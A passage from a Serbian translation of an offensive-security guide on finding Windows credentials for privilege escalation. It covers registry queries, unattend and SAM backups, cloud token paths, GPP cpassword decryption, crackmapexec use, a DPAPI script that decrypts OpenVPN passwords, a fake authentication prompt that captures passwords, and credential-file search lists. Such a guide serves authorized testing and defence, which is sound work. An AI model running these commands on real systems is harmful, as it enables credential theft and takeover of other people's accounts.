Neke starije instalacije za daljinsku podršku čuvaju nazive vrednosti povezane sa lozinkama pod fiksnim ključevima registra aplikacije. Na primer, TeamViewer-ov `SecurityPasswordAES` označavao je konfigurisanu statičku lozinku sesije u verzijama starijim od 9, prema [objašnjenju proizvođača o ključu registra](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988). Oznaka u nazivu vrednosti samo je povod za proveru: pre procene tih akreditiva proverite instaliranu verziju, čitljivost podataka vrednosti, format i trenutno ponašanje pri autentifikaciji. Za prelazak sa lozinke za daljinsku podršku na Windows nalog sa višim privilegijama dodatno je potrebno da se lozinka zaista ponovo koristi i da postoji ovlašćenje za taj nalog. Izbegavajte da u uobičajeni izlaz popisivanja uključujete šifrovani tekst i oporavljene lozinke.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Deljene tabele sa zaštićenim listovima

Ako se sumnja da čitljiva deljena radna sveska sadrži podatke o nalozima, razlikujte **šifrovanje datoteke** od zaštite radnog lista ili skrivenih kolona. [Microsoft navodi](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) da zaštita radnog lista kontroliše uređivanje i nije bezbednosna funkcija; ona sama po sebi ne dokazuje da je sadržaj radne sveske šifrovan. Pregledajte samo relevantne datoteke za koje ste ovlašćeni i izbegavajte ispisivanje mogućih tajni tokom opsežnog popisivanja. Sama putanja do čitljive datoteke `.xlsx`, zaštićeni list ili skrivena kolona ne dokazuju da akreditivi postoje niti da bilo koji nalog ima veće privilegije; zasebno proverite stvarne podatke i trenutna prava naloga.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Zadržane zakrpe izmena na CI serveru

CI server može da zadrži poslate izmene izvornog koda u svom direktorijumu podataka i nakon završetka izgradnje. [TeamCity navodi](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` kao lokaciju za čuvanje izmena pri daljinskom pokretanju; direktorijum podataka može da se podesi i ne mora da bude u okviru lokacije `ProgramData`. Čitljiva zakrpa može da sačuva uklonjene ili dodate reference na datoteku sa akreditivima, ključ za šifrovanje ili skriptu koja koristi oba. Na primer, PowerShell tok rada `ConvertTo-SecureString -Key` zahteva AES ključ, kao i šifrovani niz; [Microsoft u svojoj dokumentaciji navodi](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) da se ključ dostavlja zasebno. Najpre pregledajte samo nazive zakrpa kojima možete da pristupite, a zatim, uz ovlašćenje, proverite relevantan sadržaj, bez ispisivanja tajni u uobičajenom izlazu enumeracije. Sama putanja zakrpe, šifrovana vrednost ili referenca na ključ ne dokazuju da su akreditivi važeći niti da je pristup višem nivou privilegija moguć. Ograničite ACL-ove direktorijuma sa podacima i nemojte uključivati tajne u izmene za verzionisanje.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Prilagođeno menjanje lozinke lokalnog administratora

Interno razvijen alat za rotaciju lozinki može da čuva šifrovanu lozinku lokalnog administratora u lokalnoj usluzi, a da akreditive za skladište podataka drži u čitljivoj datoteci `.env` ili pored binarne datoteke programa za ažuriranje. Zajedno proverite zakazani zadatak programa za ažuriranje, nalog, ACL-ove konfiguracije, priključak za osluškivanje i dozvole za skladište podataka. Skladištu podataka dostupnom samo preko loopback interfejsa i dalje može da pristupi lokalni korisnik sa važećim akreditivima, ali sama autentifikacija ne dokazuje da korisnik ima dozvolu za čitanje relevantnih zapisa. Ako su seme za šifrovanje ili materijal ključa dostupni pored šifrovanog teksta, pre nego što se pouzdate u šifrovanje proverite tačan postupak izvođenja ključa. Šema koja deterministički izvodi AES ključ iz izložene semenske vrednosti pomoću Go paketa [`math/rand`](https://pkg.go.dev/math/rand) nije prikladna za zaštitu te lozinke; Go u dokumentaciji navodi da taj paket nije namenjen slučajnim vrednostima za bezbednosno osetljivu upotrebu. Pre nego što oporavljenu lozinku smatrate putem za eskalaciju privilegija, proverite da li je aktuelna i da li pripada nalogu iz lokalne grupe Administrators. Zakazani zadatak, putanja do datoteke `.env` ili šifrovani blob sami po sebi ne dokazuju nijedan od tih uslova. Nemojte ispisivati lozinke i materijal ključa u uobičajenom izlazu enumeracije.

Za upravljanje lozinkama lokalnog administratora koristite [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview). Njegova kontrola pristupa i skladištenje u direktorijumu ili u usluzi Entra razlikuju se od prilagođenog lokalnog skladišta podataka; [Elasticsearch uloge](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) takođe određuju da li autentifikovani korisnik skladišta podataka može da čita određeni indeks.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Arhive dodataka za Java servere i ponovna upotreba akreditiva

Neki dodaci za Java servere distribuiraju se kao JAR arhive u direktorijumu servera `plugins`. Čitljiv prilagođeni dodatak može da sadrži konfiguraciju ili bajtkod sa ugrađenim akreditivom usluge. Arhivu pregledajte samo uz ovlašćenje i nemojte ispisivati pronađene tajne u uobičajenom izlazu enumeracije. Sama putanja do dodatka ne dokazuje da tajna postoji, a oporavljena lozinka usluge vodi do viših privilegija samo ako važi i za nalog sa višim privilegijama. Proverite ACL-ove relevantnih datoteka i zamenite ponovo upotrebljene akreditive različitim tajnama. Погледајте [PaperMC-ово упутство за инсталацију додатака](https://docs.papermc.io/paper/adding-plugins/) да бисте сазнали распоред директоријума и [Oracle-ову документацију о JAR датотекама](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) за садржај архива.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Акредитиви за уграђену базу података Openfire-а

Openfire инсталација која користи уграђену базу података може да чува `openfire.script` у директоријуму `Openfire\embedded-db`. Ако тренутни налог може да га прочита, прегледајте заједно записе `OFUSER` и својство `passwordKey`. У [документацији о добављачу корисника](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) за Openfire наводи се да се лозинке могу чувати у обичном тексту или шифровати кључем наведеним у том својству. Повраћена лозинка је релевантна за ескалацију само ако је и даље важећа за идентитет са већим привилегијама; само име датотеке не доказује ни приступ за читање ни поновну употребу акредитива. Путања је назнака за попис, зато садржај базе података и акредитиве изоставите из уобичајеног излаза пописа.

Одвојена датотека `Openfire\conf\openfire.xml` може да открије конфигурисане портове и интерфејс за повезивање администраторске конзоле, чак и када се користи спољна база података. Openfire обично повезује администраторску конзолу са loopback интерфејсом; то и даље омогућава локалном налогу да приступи адреси ако је слушалац покренут. Заједно проверите стварни слушалац, овлашћену администраторску улогу, смернице за отпремање додатака и идентитет Openfire услуге. Администратор који може да инсталира додатак може да покрене његов код у контексту услуге; то може подразумевати високе привилегије када се услуга покреће као LocalSystem. Подударање лозинке налога или читљива путања до конфигурације сами по себи не доказују приступ администраторској конзоли нити извршавање кода. Погледајте [упутство произвођача за инсталацију и управљање додацима](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) и [својство API-ја за отпремање додатака](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Конфигурација сервера за форензичко управљање

Конфигурације сервера Velociraptor-а, које се обично зову `server.config.yaml`, могу да садрже `CA.private_key` интерног CA-а. Ако корисник са нижим привилегијама може да прочита тај кључ, можда ће моћи да генерише сертификат клијента API-ја. Да ли то доводи до виших привилегија зависи од корисничких улога на серверу, доступности API-ја и идентитета под којим се покреће сервер или циљни агент. Конфигурација клијента садржи другачије податке; њено проналажење не доказује приступ CA-у сервера. У неким окружењима приватни кључ CA-а чува се ван мреже, па читљива конфигурација сервера можда неће садржати ни кључ за потписивање.

На Windows серверу проверите ACL конфигурације **сервера** у инсталационом директоријуму и свих заштићених резервних копија. Једна могућа локација је `%ProgramFiles%\VelociraptorServer\server.config.yaml`; ако се разликује, користите путању конфигурисану за услугу. Потврдите да тренутни идентитет може да прочита датотеку и да је `CA.private_key` заиста присутан. Избегавајте исписивање приватног кључа у евиденцијама или излазу пописа. Ток рада продавца `config api_client` користи CA кључ за издавање клијентског сертификата, али је потребна и активна улога на серверу; њено креирање или мењање може захтевати приступ за упис у складиште података или поновно покретање. Постојећи привилеговани идентитет сервера може да пружи алтернативни пут чак и када ти уписи нису доступни. API упити са правима за извршавање покрећу се у контексту одговарајућег сервера или агента, који може имати веома високе привилегије.

Заштитите конфигурацију сервера и резервне копије рестриктивним ACL-овима, држите CA кључ за потписивање ван мреже кад год је то могуће и ограничите API улоге и приступ слушаоцима. Погледајте [Velociraptor API документацију](https://docs.velociraptor.app/docs/server_automation/server_api/) и [смернице за безбедносну конфигурацију](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Putty акредитиви

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY је засебан менаџер сесија. Његова изворна шифрована датотека може бити на локацији `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, док резервна копија извезене сесије може имати назив `sessions-backup.dat` и бити сачувана на другој локацији. [Водич за извоз компаније SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) наводи да су извози шифровани лозинком и да могу да садрже сесије, кључеве, скрипте, ознаке и односе; њихов [форум за подршку](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) наводи локацију изворне датотеке. Најпре проверите дозволе за датотеке и путање. Проналажење било које од тих датотека не открива њену лозинку нити доказује да су сачувани акредитиви и даље важећи или да имају веће привилегије.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Putty SSH кључеви хоста

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>SSH кључеви у регистру

SSH приватни кључеви могу бити сачувани унутар кључа регистра `HKCU\Software\OpenSSH\Agent\Keys`, па би требало да проверите има ли тамо нечег занимљивог:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Ако пронађете неки унос на тој путањи, вероватно је реч о сачуваном SSH кључу. Чува се шифрован, али се лако може дешифровати помоћу [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Више информација о овој техници потражите овде: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Ако услуга `ssh-agent` није покренута и желите да се аутоматски покреће при покретању система, покрените:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Изгледа да ова техника више није важећа. Покушао сам да направим SSH кључеве, додам их помоћу `ssh-add` и пријавим се путем SSH-а на машину. Регистар HKCU\Software\OpenSSH\Agent\Keys не постоји, а Procmon није забележио коришћење `dpapi.dll` током асиметричне аутентификације кључем.

### <span class="translation-source-anchor" id="unattended-files"></span>Датотеке за ненадгледану инсталацију

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Ове датотеке можете потражити и помоћу алатке **metasploit**: _post/windows/gather/enum_unattend_

Пример садржаја:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Резервне копије SAM-а и SYSTEM-а

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Читљиве резервне копије Windows слика (`.wim`) могу садржати и офлајн кошнице `SAM`, `SECURITY` и `SYSTEM`. Најпре проверите локално доступне директоријуме са резервним копијама или сликама и прегледајте **називе ставки** унутар слике пре издвајања било чега; сам назив датотеке `.wim` не доказује да су кошнице изложене, а уобичајене датотеке `install.wim`, `boot.wim` и слике за опоравак често су погрешни трагови. SMB deljenje je zaseban put pristupa i treba ga proveravati samo ako je to deljenje obuhvaćeno opsegom provere. Pogledajte [Microsoftova uputstva za Windows slike](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) i [referencu za datoteke registracionih košnica](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Kredencijali u oblaku

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee lista lokacija.xml

Potražite datoteku pod nazivom **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Keširana GPP lozinka

Ranije je postojala funkcija koja je omogućavala postavljanje prilagođenih lokalnih administratorskih naloga na grupu računara pomoću Group Policy Preferences (GPP). Međutim, ovaj metod je imao ozbiljne bezbednosne propuste. Prvo, objekti smernica grupe (GPO), sačuvani kao XML datoteke u fascikli SYSVOL, bili su dostupni svakom korisniku domena. Drugo, lozinke u tim GPP-ovima, šifrovane pomoću AES256 i javno dokumentovanog podrazumevanog ključa, mogao je da dešifruje svaki autentifikovani korisnik. To je predstavljalo ozbiljan rizik jer je korisnicima moglo da omogući sticanje povišenih privilegija.

Da bi se taj rizik ublažio, razvijena je funkcija za pretragu lokalno keširanih GPP datoteka koje sadrže neprazno polje „cpassword“. Kada pronađe takvu datoteku, funkcija dešifruje lozinku i vraća prilagođeni PowerShell objekat. Ovaj objekat sadrži podatke o GPP-u i lokaciji datoteke, što pomaže u prepoznavanju i otklanjanju ove bezbednosne ranjivosti.

Potražite ove datoteke u fascikli `C:\ProgramData\Microsoft\Group Policy\history` ili u fascikli _**C:\Documents i Settings\All Users\Application Data\Microsoft\Group Policy\history** (pre Windows Viste)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Za dešifrovanje cPassword vrednosti:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Upotrebite crackmapexec da biste pribavili lozinke:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Веб-конфигурација за IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Primer datoteke web.config sa kredencijalima:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Rezervne arhive u IIS korenskoj fascikli veb-sajta

Stara ZIP rezervna kopija smeštena direktno u korenskoj fascikli veb-sajta može da otkrije prethodne konfiguracione datoteke i kredencijale koji se mogu ponovo upotrebiti. Pre nego što arhivu smatrate izloženom, proverite konfigurisanu fizičku putanju sajta i da li joj se zaista može pristupiti preko HTTP-a. Podrazumevana putanja `C:\inetpub\wwwroot` samo je moguća lokacija. Brzi lokalni pregled može da izlista nazive i veličine bez otvaranja arhiva:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Naziv arhive ne potvrđuje da ona sadrži tajnu niti da kredencijal koji se iz nje dobije donosi veće privilegije.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN kredencijali

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Евиденције

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Zatražite akreditive

Uvek možete **zatražiti od korisnika da unese svoje akreditive ili akreditive drugog korisnika** ako mislite da ih zna (imajte na umu da je **direktno traženje** **akreditiva** od klijenta zaista **rizično**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Mogući nazivi datoteka koje sadrže akreditive**

Poznate datoteke koje su nekada sadržale **lozinke** u **čistom tekstu** ili **Base64** formatu

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Varijanta liste naziva datoteka bez ekstenzije Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Baze podataka Password Safe v3 obično koriste ekstenziju `.psafe3`. Podudaran naziv datoteke tretirajte kao mogući šifrovani trezor; samo njegovo postojanje ne znači da možete da ga pročitate, otključate ili koristite akreditive sačuvane u njemu. Prilikom provere mesta na kojima se takve datoteke čuvaju, proverite dostupne korisničke profile i konfigurisane korene deljenih datoteka.

Čitljiva KeePass datoteka `.kdbx` takođe je samo nagoveštaj da postoji šifrovani trezor. Za otključavanje su potrebni stvarna glavna lozinka i svi konfigurisani faktori, kao što su datoteka ključa ili nalozi. Ako se tokom ovlašćene provere u nekom unosu pronađe par LM:NT heševa, proverite navedeni nalog i utvrdite da li je NT heš aktuelan i prihvaćen u ciljnoj NTLM usluzi pre nego što razmotrite [pass-the-hash](../ntlm/README.md#pass-the-hash). Unos u trezoru sam po sebi ne daje administratorska ili SYSTEM prava; moraju postojati i udaljeni pristup usluzi, prava naloga i svaki zaseban korak izvršavanja usluge. U izveštaju inventara navedite putanju trezora i da li je čitljiv, ali nemojte ispisivati bazu podataka ni sačuvane akreditive.

Pretražite sve predložene datoteke:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Varijanta naredbe za pretragu bez ekstenzije Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Akreditivi u korpi za otpatke

Trebalo bi da proverite i korpu za otpatke i potražite akreditive u njoj

Proverite dostupne unose korpe za otpatke i potražite izbrisane rezervne kopije i arhive konfiguracije, kao i datoteke čiji nazivi izričito pominju akreditive. Korisna rezervna kopija `.7z`, `.zip` ili `.rar` može biti stara nekoliko meseci i imati uobičajen naziv datoteke. Windows čuva originalnu putanju i vreme brisanja u zapisu `$I`, a izbrisanu datoteku kao odgovarajući unos `$R`; pre otvaranja arhive proverite metapodatke i da li trenutni identitet ima pristup za čitanje. Vidljivost zavisi od volumena, korisničkog SID-a i dozvola za datoteke, tako da prazan spisak ne dokazuje da ne postoji rezervna kopija koja se može oporaviti. Naziv arhive tretirajte kao kandidata za proveru, a ne kao dokaz da sadrži važeću tajnu.

Dostupna izbrisana datoteka `.pfx` takođe može biti trag za **potpisivanje koda** . Ако садржи доступан приватни кључ, њиме се може потписати измењена PowerShell скрипта; [PowerShell захтева сертификат за потписивање кода са приватним кључем](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), а [правила издавача у AppLocker-у процењују идентитет потписника и опсег правила](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Извршавање између налога захтева да тренутни идентитет може да измени конкретну скрипту, да важеће правило прихвата настали потпис за скрипту и циљни налог, као и да заказани задатак или други потрошач са вишим привилегијама заиста покрене скрипту. Сам назив датотеке `.pfx`, предмет сертификата или скрипта у коју може да се уписује не потврђују цео ланац. Прегледајте метаподатке, ACL-ове, смернице и заказану команду пре отварања материјала приватног кључа или покретања задатка.

Такође проверите доступне базе података профила клијената за размену порука, белешке и примљене датотеке у потрази за назнакама о акредитивима. Извезени BitLocker кључ за опоравак може бити сачуван као HTML или TXT, понекад у архиви резервне копије са именом. Такав материјал може омогућити приступ засебном шифрованом волумену података који садржи старије резервне копије; прегледајте волумен и архиву само ако имате овлашћење за приступ. Ако резервна копија садржи `NTDS.dit`, за офлајн опоравак доменских акредитива потребна је и одговарајућа системска кошница `SYSTEM`, као што је описано у [току рада за резервне копије и привилеговане групе](../active-directory-methodology/privileged-groups-and-token-privileges.md). Називи датотека и закључан волумен сами по себи не потврђују да постоји употребљив кључ за опоравак или резервна копија домена.

За **опоравак лозинки** које је сачувало неколико програма можете користити: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Унутар регистра

**Друге могуће кључеве регистра са акредитивима**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Издвојите OpenSSH кључеве из регистра.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Историја прегледача

Требало би да проверите да ли постоје базе података у којима се чувају лозинке из **Chrome-а или Firefox-а** .\
Требало би да проверите да ли постоје базе података у којима се чувају лозинке из **Chrome-а, Edge-а или Firefox-а** .\
Проверите и историју, обележиваче и омиљене ставке у прегледачима, јер су можда тамо сачуване неке **лозинке** .

За уобичајени профил **Default** тренутног корисника у Edge-у, `Login Data` се налази у фасцикли `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, док је `Local State` у њеној надређеној фасцикли `User Data`. [Microsoft документује подразумевану локацију профила](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); други профил или смерница `UserDataDir` могу да је промене. Присуство датотека само указује на могуће складиште акредитива: проверите да ли су датотеке читљиве, да ли је доступан DPAPI контекст одговарајућег корисника или други овлашћени материјал кључа и да ли сачувана пријава припада налогу са вишим привилегијама. Само пописивање путања не мора да подразумева отварање базе података нити исписивање дешифрованих лозинки.

